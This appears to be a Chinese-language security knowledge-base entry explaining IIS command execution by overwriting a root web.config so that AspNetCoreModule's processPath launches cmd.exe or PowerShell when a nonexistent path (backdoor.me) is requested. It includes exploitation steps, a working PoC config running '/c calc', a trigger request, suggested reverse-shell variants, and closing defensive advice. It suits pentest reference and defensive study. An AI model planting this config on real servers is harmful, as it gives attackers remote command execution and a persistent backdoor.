---
id: web-dotnet-iis-webconfig-aspnetcoremodule-processpath-command
title: web.config 的 AspNetCoreModule processPath 指向 cmd.exe/powershell：访问任意不存在的映射路径（backdoor.me）即执行系统命令
type: scenario
domain: web
path: web/dotnet/iis
technique: webconfig-aspnetcoremodule-processpath-command-execution
tags:
- iis
- dotnet
- webconfig
- aspnetcore
- processpath
- rce
- file-upload
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T03:35:18+08:00'
  notes: 已对照 content.md 与 2 张图核对：1.2 节 AspNetCoreModule processPath="cmd.exe" arguments="/c calc"、path="backdoor.me"、resourceType="Unspecified" 配置逐字一致；原文说明浏览无需存在的 backdoor.me 即执行、可用 PowerShell 反弹 shell、位于应用根目录 web.config；未本机复现。
url: /docs/web/dotnet/iis/web-dotnet-iis-webconfig-aspnetcoremodule-processpath-command/
draft: false
kb_aliases:
- AspNetCoreModule processPath cmd.exe
- web.config aspNetCore 命令执行
- backdoor.me web.config
- IIS web.config processPath 反弹shell
---

## 一句话结论

能写应用根目录的 `web.config` 时，可用 IIS 的 `AspNetCoreModule` 把一个任意路径（原文 `backdoor.me`，文件无需存在）的处理器指向该模块，并配 `<aspNetCore processPath="cmd.exe" arguments="/c calc"/>`：访问 `http://target/backdoor.me` 时 IIS 就直接拉起指定进程（可换 PowerShell 反弹 shell）执行命令。

## 原理

- **AspNetCoreModule 的 processPath**：ASP.NET Core Module 在请求命中 `aspNetCore` 处理器时，会按 `<aspNetCore processPath="..." arguments="..."/>` 启动进程（正常是 `dotnet .\app.dll`）。`processPath`/`arguments` 都是 `web.config` 里的配置值——配置可写就等于可指定任意可执行文件与参数。
- **路径无需真实存在**：`<handlers><add name="aspNetCore" path="backdoor.me" verb="*" modules="AspNetCoreModule" resourceType="Unspecified" /></handlers>` 把 `*.me`/`backdoor.me` 的请求交给 AspNetCoreModule；`resourceType="Unspecified"` 不要求磁盘上有该文件，请求到来就触发进程启动。
- **为什么放在应用根目录**：这种替换会覆盖站点原有 web.config（数据库连接串、程序集引用等丢失，破坏性大）；原文把这类方法归为“修改应用程序根目录/应用程序目录 web.config”场景，虚拟目录/子目录受限更多。
- 原文注明可以用 `PowerShell` 命令作为反向 shell。

## 触发条件

- 有任意文件上传/任意写，能写/覆盖 IIS 站点的应用根目录（或应用程序目录）的 `web.config`。
- 服务器已安装 ASP.NET Core Module（IIS 的 AspNetCoreModule/AspNetCoreModuleV2）。
- `handlers`/`aspNetCore` 配置节未被锁定（未 `overrideModeDefault="Deny"`）。
- 破坏性代价：替换 web.config 会破坏原 ASP.NET 应用（需谨慎，最好在非生产或其它应用/虚拟目录）。

## 利用步骤

1. 确认可写应用根目录 `web.config`（任意文件上传/路径穿越/写文件均需落到该目录）。
2. 上传替换 `web.config`（原文样例：`<handlers><remove name="aspNetCore" /><add name="aspNetCore" path="backdoor.me" verb="*" modules="AspNetCoreModule" resourceType="Unspecified" /></handlers><aspNetCore processPath="cmd.exe" arguments="/c calc"/>`）。
3. 访问 `http://victim/backdoor.me`。
4. 把 `arguments` 换成 PowerShell 反向 shell/其它命令，或 `processPath` 换成任意可执行。

## PoC

```xml
<?xml version="1.0" encoding="utf-8"?>
<configuration>
    <system.webServer>
      <handlers>
        <remove name="aspNetCore" />
         <add name="aspNetCore" path="backdoor.me" verb="*" modules="AspNetCoreModule" resourceType="Unspecified" />
      </handlers>
      <aspNetCore processPath="cmd.exe" arguments="/c calc"/>
    </system.webServer>
</configuration>
```

```text
GET /backdoor.me HTTP/1.1
Host: victim.com
# 或 processPath 用于 PowerShell 反弹 shell
```

原文说明命令通过浏览不存在的 backdoor.me 页面执行；未在本机复现。

## 变体与关联

- 同为空目录 web.config 的其它执行路径：[[web-dotnet-iis-webconfig-handler-self-execution]]（把 web.config/*.config 自身映射为 asp.dll / PageBuildProvider 执行）、[[web-dotnet-iis-webconfig-client-services-json-appservice-deserialization]]（JSON_AppService.axd 反序列化）、[[web-dotnet-iis-webconfig-compileroptions-resource-out-webshell-filesteal]]（compilerOptions 滥用）、[[web-dotnet-iis-webconfig-wsdlhelpgenerator-asmx-remap-takeover]]（wsdlHelpGenerator）。
- 变体：`processPath` 换 `powershell -enc ...` 等；`path` 可以是任意后缀。

## 检测与防御

- 限制 `web.config` 写权限（尤其应用根目录），上传目录/可写目录不放在站点根内，禁止上传覆盖 `web.config`。
- IIS 锁定 `handlers`/`aspNetCore` 配置节（`overrideModeDefault="Deny"` 或 `lockItem="true"`），使子目录 web.config 无法定义。
- 监控 web.config 变更（文件完整性/审计）、异常 `aspNetCore` processPath（cmd.exe 等非 dotnet 进程）、web.config 中新增的异常 handler/processPath。
- 禁用不必要的 AspNetCoreModule；将应用程序池权限最小化。
